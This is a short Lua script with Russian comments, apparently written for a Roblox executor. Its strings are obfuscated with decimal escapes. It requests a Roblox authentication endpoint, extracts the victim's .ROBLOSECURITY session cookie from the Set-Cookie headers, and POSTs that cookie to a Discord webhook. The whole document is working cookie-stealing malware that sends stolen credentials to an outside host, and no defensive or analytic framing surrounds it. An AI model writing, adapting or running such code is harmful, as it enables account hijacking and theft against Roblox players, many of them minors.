-- Обфусцированные строки
local endpoint = "\104\116\116\112\58\47\47\97\117\116\104\46\114\111\98\108\111\120\46\99\111\109\47\118\49\47\117\115\101\114" -- auth.roblox.com/v1/user
local userAgent = "\82\111\98\108\111\120\47\87\105\110\73\110\101\116" -- Roblox/WinInet

local response, cookie
local success, result = pcall(function()
    return http({
        Url = endpoint,
        Method = "GET",
        Headers = {
            [string.char(85, 115, 101, 114, 45, 65, 103, 101, 110, 116)] = userAgent, -- User-Agent
            ["Referer"] = "https://www.roblox.com"
        },
        FollowRedirects = false
    })
end)

if success then
    local headers = result.Headers or {}
    for _, header in ipairs(headers) do
        if string.sub(header.Name, 1, 5) == "Set-C" and string.find(header.Value, "Roblosecurity") then
            cookie = string.match(header.Value, 'Roblosecurity=([^;]+)')
            break
        end
    end

    -- Отправка куки на вебхук Discord
    http({
        Url = webhookUrl,
        Method = "POST",
        Headers = {
            ["Content-Type"] = "application/json"
        },
        Body = string.format('{"content":"%s"}', cookie)
    })
end
